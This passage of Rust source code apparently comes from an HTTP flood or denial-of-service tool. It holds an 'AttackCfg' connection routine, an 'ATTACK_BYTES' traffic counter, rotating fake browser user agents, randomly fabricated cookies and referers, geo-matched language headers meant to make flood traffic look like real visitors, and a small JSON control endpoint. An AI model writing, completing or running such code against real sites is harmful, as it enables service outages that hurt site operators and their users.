        s.push_str(&cfg.postdata);
    }
    s.into_bytes()
}

const UAS: &[&str] = &[
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36 Edg/125.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:126.0) Gecko/20100101 Firefox/126.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36 OPR/109.0.0.0",
];

fn pick_ua(mode: &str, rng: &mut Rng) -> String {
    if mode == "random" || mode.is_empty() {
        UAS[rng.below(UAS.len())].to_string()
    } else {
        mode.to_string()
    }
}

fn pick_cookie(mode: &str, rng: &mut Rng) -> String {
    if mode == "random" || mode.is_empty() {
        const NAMES: &[&str] = &["_ga", "sessionid", "csrftoken", "PHPSESSID", "_gid", "device_id"];
        let name = NAMES[rng.below(NAMES.len())];
        let n = rng.next();
        let n2 = rng.next();
        format!("{name}={:016x}{:016x}; _fbp=fb.1.{}.{}", n, n2, 1_700_000_000_000u64 + n % 1_000_000, n2 % 999_999_999)
    } else if mode == "none" || mode == "off" {
        String::new()
    } else {
        mode.to_string()
    }
}

fn pick_referer(mode: &str, rng: &mut Rng) -> String {
    if mode == "random" || mode.is_empty() {
        const REFS: &[&str] = &[
            "https://www.google.com/",
            "https://www.bing.com/",
            "https://t.co/",
            "https://www.facebook.com/",
            "https://www.instagram.com/",
        ];
        REFS[rng.below(REFS.len())].to_string()
    } else if mode == "none" || mode == "off" {
        String::new()
    } else {
        mode.to_string()
    }
}

fn lang_for_geo(geo: &str) -> &'static str {
    match geo.to_ascii_uppercase().as_str() {
        "ID" => "id-ID,id;q=0.9,en;q=0.8",
        "US" => "en-US,en;q=0.9",
        "UA" => "uk-UA,uk;q=0.9,en;q=0.8",
        "RU" => "ru-RU,ru;q=0.9,en;q=0.8",
        "DE" => "de-DE,de;q=0.9,en;q=0.8",
        "JP" => "ja-JP,ja;q=0.9,en;q=0.8",
        _ => "en-US,en;q=0.9",
    }
}

async fn connect(cfg: &AttackCfg) -> std::io::Result<Stream> {
    let tcp = tokio::time::timeout(
        Duration::from_secs(5),
        TcpStream::connect((cfg.host.as_str(), cfg.port)),
    )
    .await
    .map_err(|_| std::io::Error::new(std::io::ErrorKind::TimedOut, "connect timeout"))??;

    if !cfg.tls {
        return Ok(Box::new(tcp));
    }
    let connector = cfg
        .connector
        .as_ref()
        .ok_or_else(|| std::io::Error::new(std::io::ErrorKind::Other, "tls not ready"))?;
    let tls = connector
        .connect(cfg.server_name.clone(), tcp)
        .await
        .map_err(|e| std::io::Error::new(std::io::ErrorKind::Other, format!("tls: {e}")))?;
    Ok(Box::new(tls))
}

async fn read_response(
    stream: &mut dyn IoStream,
    read_buf: &mut [u8],
    header_buf: &mut Vec<u8>,
) -> std::io::Result<(u16, bool)> {
    header_buf.clear();
    loop {
        let n = stream.read(read_buf).await?;
        if n == 0 {
            return Ok((0, false));
        }
        ATTACK_BYTES.fetch_add(n as u64, Ordering::Relaxed);
        header_buf.extend_from_slice(&read_buf[..n]);
        if let Some(pos) = find_subseq(header_buf, b"\r\n\r\n") {
            let head_end = pos + 4;
            let head = &header_buf[..pos];
            let body_already = header_buf.len() - head_end;
            let code = first_line_status(head);
            let chunked = header_value(head, b"transfer-encoding")
                .map(|v| v.windows(7).any(|w| w.eq_ignore_ascii_case(b"chunked")))
                .unwrap_or(false);
            let conn_close = header_value(head, b"connection")
                .map(|v| v.windows(5).any(|w| w.eq_ignore_ascii_case(b"close")))
                .unwrap_or(false);
            if chunked || conn_close {
                return Ok((code, false));
            }
            if let Some(cl) = header_value(head, b"content-length")
                .and_then(|v| std::str::from_utf8(v).ok())
                .and_then(|s| s.trim().parse::<usize>().ok())
            {
                if cl > BODY_CAP {
                    return Ok((code, false));
                }
                let mut remaining = cl.saturating_sub(body_already);
                while remaining > 0 {
                    let n = stream.read(read_buf).await?;
                    if n == 0 {
                        return Ok((code, false));
                    }
                    ATTACK_BYTES.fetch_add(n as u64, Ordering::Relaxed);
                    remaining = remaining.saturating_sub(n);
                }
                return Ok((code, true));
            }
            return Ok((code, false));
        }
        if header_buf.len() > 16384 {
            return Ok((0, false));
        }
    }
}

async fn send_json(sock: &mut TcpStream, code: u16, body: &str) -> std::io::Result<()> {
    let reason = match code {
        200 => "OK",
        400 => "Bad Request",
        403 => "Forbidden",
        404 => "Not Found",
        405 => "Method Not Allowed",
        429 => "Too Many Requests",
        431 => "Request Header Fields Too Large",
        502 => "Bad Gateway",
        _ => "Error",
    };
    let resp = format!(
        "HTTP/1.1 {code} {reason}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    sock.write_all(resp.as_bytes()).await?;
    sock.flush().await?;
    Ok(())
}

fn parse_query(q: &str) -> Vec<(String, String)> {
    let mut out = Vec::new();
    for pair in q.split('&') {
        if pair.is_empty() {
            continue;
        }
        let (k, v) = match pair.split_once('=') {
            Some((a, b)) => (a, b),
            None => (pair, ""),
        };
        out.push((percent_decode(k), percent_decode(v)));
    }
    out
}

fn percent_decode(s: &str) -> String {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        match b[i] {
            b'+' => {
                out.push(b' ');
                i += 1;
            }
            b'%' if i + 2 < b.len() => {
                let h = hexval(b[i + 1]);
                let l = hexval(b[i + 2]);
                if let (Some(h), Some(l)) = (h, l) {
                    out.push((h << 4) | l);
                    i += 3;
                } else {
                    out.push(b'%');
                    i += 1;
                }
            }
            c => {
                out.push(c);
                i += 1;
            }
        }
    }
    String::from_utf8_lossy(&out).into_owned()
}

fn hexval(c: u8) -> Option<u8> {
    match c {
        b'0'..=b'9' => Some(c - b'0'),
        b'a'..=b'f' => Some(c - b'a' + 10),
        b'A'..=b'F' => Some(c - b'A' + 10),
        _ => None,
    }
}

fn split_host_port(authority: &str, default: u16) -> Result<(String, u16, bool), String> {
    if let Some(rest) = authority.strip_prefix('[') {
        if let Some(end) = rest.find(']') {
            let host = rest[..end].to_string();
            let after = &rest[end + 1..];
            if let Some(p) = after.strip_prefix(':') {
                let port = p.parse::<u16>().map_err(|_| "port tidak valid".to_string())?;
                return Ok((host, port, true));
            }
            return Ok((host, default, false));
        }
    }
    match authority.rsplit_once(':') {
        Some((h, p)) if !h.is_empty() && !p.is_empty() && p.bytes().all(|b| b.is_ascii_digit()) => {
            let port = p.parse::<u16>().map_err(|_| "port tidak valid".to_string())?;
            Ok((h.to_string(), port, true))
        }
        _ => Ok((authority.to_string(), default, false)),
    }
}

fn json_escape(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for c in s.chars() {
        match c {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            c if (c as u32) < 0x20 => out.push_str(&format!("\\u{:04x}", c as u32)),
            c => out.push(c),
        }
    }
    out
}

fn find_subseq(hay: &[u8], needle: &[u8]) -> Option<usize> {
    if needle.is_empty() || hay.len() < needle.len() {
        return None;
    }
    hay.windows(needle.len()).position(|w| w == needle)
}

fn trim_ascii(s: &[u8]) -> &[u8] {
    let mut start = 0usize;
    let mut end = s.len();
    while start < end && (s[start] == b' ' || s[start] == b'\t') {
        start += 1;
    }
    while end > start && (s[end - 1] == b' ' || s[end - 1] == b'\t' || s[end - 1] == b'\r') {
        end -= 1;
    }
    &s[start..end]
}

fn first_line_status(head: &[u8]) -> u16 {
    let line_end = head
        .iter()
        .position(|&b| b == b'\n')
        .unwrap_or(head.len());
    let line = &head[..line_end];
    let mut it = line.split(|&b| b == b' ').filter(|p| !p.is_empty());
    let _ = it.next();
    it.next()
        .and_then(|s| std::str::from_utf8(s).ok())
        .and_then(|s| s.trim().parse::<u16>().ok())
        .unwrap_or(0)
}

fn header_value<'a>(head: &'a [u8], name: &[u8]) -> Option<&'a [u8]> {
    for line in head.split(|&b| b == b'\n') {
        let line = if line.ends_with(b"\r") {
            &line[..line.len() - 1]
        } else {
            line
        };
        if let Some(colon) = line.iter().position(|&b| b == b':') {
            let (k, v) = (&line[..colon], &line[colon + 1..]);
            if k.eq_ignore_ascii_case(name) {
                return Some(trim_ascii(v));
            }
        }
    }
    None
}

fn now_seed() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_nanos() as u64)
        .unwrap_or(0x1234_5678_9abc_def0)
}

#[allow(dead_code)]
fn _unused(_: SocketAddr) {}
